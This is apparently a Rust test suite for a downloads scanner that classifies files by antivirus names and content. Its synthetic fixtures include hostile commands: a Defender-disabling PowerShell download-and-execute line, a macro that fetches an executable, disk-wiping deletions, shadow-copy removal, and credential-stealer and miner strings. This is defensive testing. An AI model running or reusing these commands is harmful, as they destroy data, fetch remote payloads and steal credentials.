//! More than a hundred things that lie in the Downloads of somebody who tries out a lot, each with the answer it must get. The names
//! are those the antiviruses really write; the files are harmless, put together here so that they only look like the thing. The dangerous
//! words stand in pieces, or a scanner would take this page for what it describes.

use super::judge::judge;
use super::*;
use Level::{Danger, Quiet, Watch};
use Threat::*;
use std::io::Write;

const ENGINES: [&str; 5] = ["Microsoft", "Kaspersky", "ESET-NOD32", "Sophos", "Avast"];
fn vt(of: u32, names: &[(&str, &str)]) -> Option<Opinion> {
    Some(Opinion { state: "known".into(), bad: names.len() as u32, of, names: names.iter().map(|(a, b)| (a.to_string(), b.to_string())).collect(), ..Opinion::default() })
}
fn done(mut r: Row) -> Row {
    weigh(&mut r);
    weighed(&mut r);
    r
}
struct Count(usize, Vec<String>);
impl Count {
    fn must(&mut self, what: &str, r: &Row, level: Level, threat: Option<Threat>, safe: Option<bool>) {
        self.0 += 1;
        if r.level != level || r.threat != threat || safe.is_some_and(|s| s != r.safe) {
            self.1.push(format!("{what}: {:?} {:?} safe {} instead of {level:?} {threat:?} {safe:?} ({}) {:?}", r.level, r.threat, r.safe, r.why, r.signs.iter().map(|s| (&s.weight, &s.text)).collect::<Vec<_>>()));
        }
    }
}

/// The twenty kinds, as five makers name them.
const KINDS: [(Threat, [&str; 5]); 20] = [
    (Virus, ["Virus:Win32/Sality.AT", "Virus.Win32.Sality.gen", "Win32/Sality.NBA", "W32/Sality-D", "Win32:SaliCode [Inf]"]),
    (Worm, ["Worm:Win32/Conficker.C", "Net-Worm.Win32.Kido.ih", "Win32/Conficker.AA worm", "Mal/Conficker-A", "Win32:Confi [Wrm]"]),
    (Trojan, ["Trojan:Win32/Glupteba.RPX", "Trojan.Win32.Agent.xbqk", "Win32/Kryptik.HYZA", "Troj/Agent-BKJD", "Win32:TrojanX-gen [Trj]"]),
    (Ransomware, ["Ransom:Win32/LockBit.AC", "Trojan-Ransom.Win32.Lockbit.ae", "Win32/Filecoder.Lockbit.K", "Troj/Ransom-GXQ", "Win32:RansomX-gen [Ransom]"]),
    (Spyware, ["TrojanSpy:Win32/Ursnif.HX", "Trojan-Spy.Win32.Ursnif.afkk", "Win32/Spy.Ursnif.CJ", "Troj/Ursnif-GE", "Win32:SpyX-gen [Spy]"]),
    (Keylogger, ["TrojanSpy:MSIL/Keylogger.AB", "Trojan-Spy.MSIL.Hawkeye.bkq", "MSIL/Spy.Keylogger.FHQ", "Troj/Keylog-AQ", "MSIL:Keylogger-AX [Spy]"]),
    (Stealer, ["PWS:MSIL/RedLine.GA", "Trojan-PSW.MSIL.Reline.gen", "MSIL/Spy.RedLine.A", "Troj/Redline-Y", "Win32:PWSX-gen [Trj]"]),
    (Adware, ["Adware:Win32/Neoreklami", "not-a-virus:AdWare.Win32.Neoreklami.aa", "Win32/Adware.Neoreklami.JA", "Neoreklami (PUA)", "Win32:AdwareX-gen [Adw]"]),
    (Rootkit, ["Trojan:WinNT/Necurs.A!rootkit", "Rootkit.Win32.Necurs.gen", "Win32/Rootkit.Kryptik.ABC", "Troj/Rootkit-KL", "Win32:Rootkit-gen [Rtk]"]),
    (Backdoor, ["Backdoor:Win32/CobaltStrike.NP", "Backdoor.Win32.Cobalt.ab", "Win32/CobaltStrike.Artifact.A", "ATK/Cobalt-A", "Win32:BackdoorX-gen [Trj]"]),
    (Rat, ["Backdoor:MSIL/AsyncRat.AD", "Backdoor.MSIL.Crysan.gen", "MSIL/AsyncRAT.A", "Troj/AsyncRat-B", "Win32:DropperX-gen [Drp]"]),
    (Dropper, ["TrojanDropper:Win32/Bunitu.A", "Trojan-Dropper.Win32.Agent.bjt", "Win32/TrojanDropper.Agent.SOV", "Mal/Generic-S", "Win32:DropperX-gen [Drp]"]),
    (Downloader, ["TrojanDownloader:Win32/Upatre.A", "Trojan-Downloader.Win32.Upatre.b", "Win32/TrojanDownloader.Waski.A", "Troj/Upatre-XX", "Win32:DownloaderX-gen"]),
    (Miner, ["Trojan:Win64/CoinMiner.RA", "Trojan.Win64.Miner.gen", "Win64/CoinMiner.QG", "XMRig Miner (PUA)", "Win64:CoinminerX-gen [Trj]"]),
    (Wiper, ["DoS:Win32/HermeticWiper.A", "HEUR:Trojan.Win32.HermeticWiper.gen", "Win32/KillDisk.NCV", "Troj/KillDisk-G", "Win32:WiperX-gen"]),
    (Bot, ["Backdoor:Linux/Mirai.B", "HEUR:Backdoor.Linux.Mirai.b", "Linux/Mirai.OX", "Linux/DDoS-CI", "ELF:Mirai-GH [Trj]"]),
    (Macro, ["TrojanDownloader:O97M/Emotet.AB", "HEUR:Trojan-Downloader.MSOffice.SLoad.gen", "VBA/TrojanDownloader.Agent.QWE", "Troj/DocDl-AEWQ", "VBA:Downloader-XYZ [Trj]"]),
    (Bootkit, ["Trojan:Win32/Bootkit.A", "Rootkit.Boot.Alureon.a", "Win32/Bootkit.BlackLotus.A", "Troj/Bootkit-C", "MBR:Bootkit-A [Rtk]"]),
    (Scareware, ["Rogue:Win32/Winwebsec", "Trojan-FakeAV.Win32.SecurityShield.a", "Win32/Adware.SecurityShield", "Mal/FakeAV-CX", "Win32:FakeAV-DDX"]),
    (Unwanted, ["PUA:Win32/InstallCore", "not-a-virus:RiskTool.Win32.BitMiner", "Win32/InstallCore.AZ potentially unwanted", "Install Core (PUA)", "Win32:PUP-gen [PUP]"]),
];

#[test]
fn each_of_the_twenty_kinds_is_named() {
    let mut c = Count(0, vec![]);
    for (kind, names) in KINDS {
        let level = if matches!(kind, Adware | Unwanted) { Watch } else { Danger };
        let all: Vec<(&str, &str)> = ENGINES.into_iter().zip(names).collect();
        // Five makers among seventy; then only Windows Defender, as on a computer without a key.
        c.must(&format!("{kind:?}, VirusTotal"), &done(Row { virustotal: vt(70, &all), acts: true, ..blank("setup.exe".into(), Path::new("/d/setup.exe"), "") }), level, Some(kind), Some(false));
        c.must(&format!("{kind:?}, Defender"), &done(Row { defender: Some(names[0].into()), acts: true, ..blank("setup.exe".into(), Path::new("/d/setup.exe"), "") }), level, Some(kind), Some(false));
    }
    println!("{} cases", c.0);
    assert!(c.1.is_empty(), "{:#?}", c.1);
}

#[test]
fn what_is_safe_and_said_to_be_bad() {
    let mut c = Count(0, vec![]);
    let r = || Row { acts: true, ..blank("tool.exe".into(), Path::new("/d/tool.exe"), "") };
    let good = || Some(Seal::Good { by: "Somebody".into() });
    let bd = |n: &'static str| ["BitDefender", "GData", "Emsisoft", "ALYac", "MicroWorld-eScan", "Arcabit", "VIPRE", "CTX", "FireEye"].map(|e| (e, n));
    for (what, row) in [
        ("a small tool packed with UPX", Row { virustotal: vt(72, &[("SecureAge", "Malicious"), ("Bkav", "W64.AIDetectMalware"), ("Jiangmin", "Trojan.Generic.hxkq")]), ..r() }),
        ("a program made with PyInstaller", Row { virustotal: vt(71, &[("Microsoft", "Trojan:Win32/Wacatac.B!ml"), ("Zillya", "Trojan.Agent.Win64.1"), ("SecureAge", "Malicious"), ("Skyhigh", "BehavesLike.Win64.Generic.tc")]), ..r() }),
        ("an AutoHotkey script made a program", Row { virustotal: vt(70, &[("Cylance", "Unsafe"), ("MaxSecure", "Trojan.Malware.7164915.susgen"), ("Ikarus", "Trojan.Autohotkey")]), ..r() }),
        ("one engine under nine names", Row { virustotal: vt(72, &bd("Gen:Variant.Zusy.554928")), ..r() }),
        ("one engine under nine names, a firm one", Row { virustotal: vt(72, &bd("Trojan.GenericKD.72528881")), ..r() }),
        ("Avast and AVG, who are one", Row { virustotal: vt(70, &[("Avast", "Win64:Evo-gen [Trj]"), ("AVG", "Win64:Evo-gen [Trj]")]), ..r() }),
        ("a mod loader Defender guesses about", Row { defender: Some("Trojan:Win32/Wacatac.B!ml".into()), virustotal: vt(71, &[("Microsoft", "Trojan:Win32/Wacatac.B!ml")]), ..r() }),
        ("a signed game launcher Defender guesses about", Row { defender: Some("Trojan:Win32/Sabsik.FL.B!ml".into()), seal: good(), ..r() }),
        ("a game with protection against cheaters", Row { virustotal: vt(70, &[("Elastic", "malicious (moderate confidence)")]), signs: vec![sign(Weight::Note, "wrapped")], ..r() }),
        ("an emulator nobody signed, in Temp", Row { virustotal: vt(70, &[]), signs: vec![sign(Weight::Odd, "a"), sign(Weight::Odd, "b")], seal: Some(Seal::None), ..r() }),
        ("a file the public list calls bad, and nobody else", Row { listed: Some(Listed { state: "bad".into(), ..Listed::default() }), virustotal: vt(70, &[]), ..r() }),
        ("a signed tool of an administrator", Row { seal: good(), signs: vec![sign(Weight::Odd, "a"), sign(Weight::Bad, "b")], ..r() }),
        ("signed, and two small engines against it", Row { seal: good(), virustotal: vt(71, &[("Trapmine", "suspicious.low.ml.score"), ("APEX", "Malicious")]), ..r() }),
        ("a cheat trainer the user trusts", Row { trusted: true, defender: Some("HackTool:Win32/GameHack".into()), ..r() }),
        ("five guesses of five makers", Row { virustotal: vt(70, &[("Microsoft", "Program:Win32/Wacapew.C!ml"), ("Avast", "FileRepMalware"), ("Symantec", "ML.Attribute.HighConfidence"), ("Sophos", "Generic ML PUA (PUA)"), ("Malwarebytes", "Malware.AI.123")]), ..r() }),
    ] {
        c.must(what, &done(row), Quiet, None, Some(true));
    }
    println!("{} cases", c.0);
    assert!(c.1.is_empty(), "{:#?}", c.1);
}

fn exe(words: &str) -> Vec<u8> {
    let mut b = vec![0u8; 0x200];
    b[..2].copy_from_slice(b"MZ");
    b[0x3C] = 0x80;
    b[0x80..0x84].copy_from_slice(b"PE\0\0");
    b.extend_from_slice(words.as_bytes());
    b
}
fn packed(files: &[(&str, Vec<u8>)], locked: bool) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (n, b) in files {
        let o = zip::write::SimpleFileOptions::default();
        if locked { z.start_file(*n, o.with_aes_encryption(zip::AesMode::Aes256, "secret")).unwrap() } else { z.start_file(*n, o).unwrap() }
        z.write_all(b).unwrap();
    }
    z.finish().unwrap().into_inner()
}
/// A document with a macro, packed the way Word does it.
fn document(code: &str) -> Vec<u8> {
    let text = format!("Attribute VB_Name = \"ThisDocument\"\r\n{code}");
    let mut chunk = vec![];
    for eight in text.as_bytes().chunks(8) {
        chunk.push(0);
        chunk.extend_from_slice(eight);
    }
    let mut stream = vec![9, 9, 9, 9, 1];
    stream.extend((0xB000u16 | (chunk.len() - 1) as u16).to_le_bytes());
    stream.extend(chunk);
    let mut c = cfb::CompoundFile::create(std::io::Cursor::new(Vec::new())).unwrap();
    c.create_storage("/VBA").unwrap();
    c.create_stream("/VBA/ThisDocument").unwrap().write_all(&stream).unwrap();
    c.flush().unwrap();
    packed(&[("word/document.xml", b"<a/>".to_vec()), ("word/vbaProject.bin", c.into_inner().into_inner())], false)
}

#[test]
fn files_as_they_lie_in_downloads() {
    let dir = tempfile::tempdir().unwrap();
    let mut c = Count(0, vec![]);
    let mut look = |name: &str, bytes: Vec<u8>, level: Level, threat: Option<Threat>, safe: bool| {
        let p = dir.path().join("x");
        std::fs::write(&p, bytes).unwrap();
        let r = read(blank(name.into(), &p, ""), Some(&p), false);
        c.must(name, &r, level, threat, Some(safe));
    };
    let t = |s: &str| s.replace('~', "").into_bytes();
    // ── safe, and sure of it: they cannot do anything by themselves
    for (n, b) in [
        ("holiday.jpg", &b"\xFF\xD8\xFF\xE0 picture"[..]), ("logo.png", b"\x89PNG\r\n\x1a\n"), ("cat.gif", b"GIF89a"), ("song.mp3", b"ID3\x04"), ("film.mp4", b"\0\0\0\x20ftypisom"), ("film.mkv", b"\x1A\x45\xDF\xA3"),
        ("notes.txt", b"milk and bread"), ("list.csv", b"a;b\n1;2"), ("font.ttf", b"\0\x01\0\0"), ("bill.pdf", b"%PDF-1.7 hello"), ("data.json", b"{\"a\":1}"), ("game.sav", b"SAVE0001"), ("subtitles.srt", b"1\n00:00:01"), ("model.stl", b"solid cube"),
        ("about-miners.txt", b"xmrig connects with a pool"),
    ] { look(n, b.to_vec(), Quiet, None, true); }
    // ── nothing found, but nobody vouches for them yet
    look("7-zip-setup.exe", exe("7-Zip installer"), Quiet, None, false);
    look("tool.exe", { let mut b = exe(""); b[0x86] = 1; b[0x98..0x9C].copy_from_slice(b"UPX0"); b }, Quiet, None, false);
    look("mod.jar", packed(&[("META-INF/MANIFEST.MF", b"Main-Class: a".to_vec())], false), Quiet, None, false);
    look("source.zip", packed(&[("src/main.py", b"print(1)".to_vec()), ("run.bat", b"py main.py".to_vec())], false), Quiet, None, false);
    look("setup.zip", packed(&[("setup.exe", exe(""))], false), Quiet, None, false);
    look("locked.zip", packed(&[("setup.exe", exe(""))], true), Quiet, None, false);
    look("start.bat", t("@echo off\r\ncd /d %~~dp0\r\nnode server.js\r\n"), Quiet, None, false);
    look("clean-temp.bat", t("@echo off\r\ndel /f /s /q %temp%\\*\r\nrd /s /q C:\\Temp\r\n"), Quiet, None, false);
    look("choco.ps1", t("iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"), Quiet, None, false);
    look("debloat.ps1", t("Get-AppxPackage *xbox* | Remove-AppxPackage\nSet-MpPreference -DisableRealtime~Monitoring $true"), Quiet, None, false);
    look("free-space.cmd", t("vssadmin delete sha~dows /for=c: /oldest"), Quiet, None, false);
    look("tweak.reg", t("Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\X]\r\n\"a\"=\"b\""), Quiet, None, false);
    look("bot.py", t("import requests\nrequests.post('https://discord.com/api/web~hooks/1/abc', json={'content': 'hi'})"), Quiet, None, false);
    look("hotkeys.exe", exe("GetAsyncKeyState SetWindowsHookEx volume up"), Quiet, None, false);
    look("passwords-import.exe", exe("\\Login Data \\Local State chrome import"), Quiet, None, false);
    look("budget.xlsm", document("Sub Workbook_Open()\r\nRange(\"A1\").Value = Date\r\nEnd Sub"), Quiet, None, false);
    look("report.docx.lnk", b"\x4C\0\0\0\x01\x14\x02\0 C:\\Users\\a\\report.docx".to_vec(), Quiet, None, false);
    look("scanner.exe", exe("asyn~crat nj~rat xw~orm dc~rat dark~comet CurrentVersion\\Run".replace('~', "").as_str()), Quiet, None, false);
    look("driver.sys", exe("IoCreateDevice"), Quiet, None, false);
    look("installer.msi", b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".to_vec(), Quiet, None, false);
    look("linux-tool", b"\x7FELF\x02\x01\x01".to_vec(), Quiet, None, false);
    // ── dangerous, and hidden
    look("invoice.pdf.exe", exe(""), Danger, Some(Trojan), false);
    look("photo.jpg.scr", exe(""), Danger, Some(Trojan), false);
    look("holiday.jpg", exe(""), Danger, Some(Trojan), false);
    look("song.mp3", exe(""), Danger, Some(Trojan), false);
    look("Annual\u{202E}fdp.exe", exe(""), Danger, Some(Trojan), false);
    look("documents.zip", packed(&[("bill.pdf.exe", exe(""))], false), Danger, Some(Trojan), false);
    look("eicar.com", String::from_utf8(t("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EI~CAR-STANDARD-ANTI~VIRUS-TEST-FILE!$H+H*")).unwrap().into_bytes(), Danger, Some(Trojan), false);
    look("svc-helper.exe", exe(&"strat~um+tcp://pool.example:3333 xm~rig rand~omx cryptonight".replace('~', "")), Danger, Some(Miner), false);
    look("run.bat", t("start /min helper.exe -o strat~um+tcp://pool.example:3333 -u wallet --algo rand~omx"), Danger, Some(Miner), false);
    look("free-nitro.exe", exe(&"\\Login D~ata \\Local St~ate https://discord.com/api/web~hooks/1/x".replace('~', "")), Danger, Some(Stealer), false);
    look("generator.py", t("p = base + '/Login D~ata'\ns = base + '/Local St~ate'\npost('https://api.tele~gram.org/bot1:a/sendDocument')"), Danger, Some(Stealer), false);
    look("updater.exe", exe(&"GetAsync~KeyState [BACK~SPACE] smtp.gmail.com".replace('~', "")), Danger, Some(Keylogger), false);
    look("logger.py", t("from pyn~put import keyboard\nkey~log = ''\npost('https://discord.com/api/web~hooks/1/x')"), Danger, Some(Keylogger), false);
    look("crack.exe", exe(&"vssadmin delete sha~dows All your files are encry~pted. Pay with Bit~coin".replace('~', "")), Danger, Some(Ransomware), false);
    look("client.exe", exe(&"Async~RAT schtasks /cre~ate /sc onlogon".replace('~', "")), Danger, Some(Rat), false);
    look("fix.bat", t("@echo off\r\nrd /s /q C:\\\r\n"), Danger, Some(Wiper), false);
    look("boost.cmd", t("del /f /s /q C:\\Win~dows\\System32\\*\r\n"), Danger, Some(Wiper), false);
    look("speedup.ps1", t("Set-MpPreference -DisableRealtime~Monitoring $true; IEX (New-Object Net.WebClient).Download~String('http://x/a')"), Danger, Some(Downloader), false);
    look("offer.docm", document(&"Sub Auto~Open()\r\nShell \"power~shell -c (New-Object Net.WebClient).Download~File('http://x/a.exe','a.exe')\"\r\nEnd Sub".replace('~', "")), Danger, Some(Macro), false);
    look("letter.docx", packed(&[("word/vbaProject.bin", b"x".to_vec())], false), Danger, Some(Trojan), false);
    println!("{} cases", c.0);
    assert!(c.1.is_empty(), "{} of {} wrong: {:#?}", c.1.len(), c.0, c.1);
}

#[test]
fn a_question_is_not_an_alarm() {
    let r = |signs| Row { signs, acts: true, ..blank("a.exe".into(), Path::new("/a.exe"), "") };
    assert_eq!(judge(&r(vec![sign(Weight::Odd, "a")])).0, Quiet);
    let two = done(r(vec![sign(Weight::Odd, "a"), sign(Weight::Odd, "b")]));
    assert_eq!((two.level, two.threat, two.safe), (Watch, None, false));
}
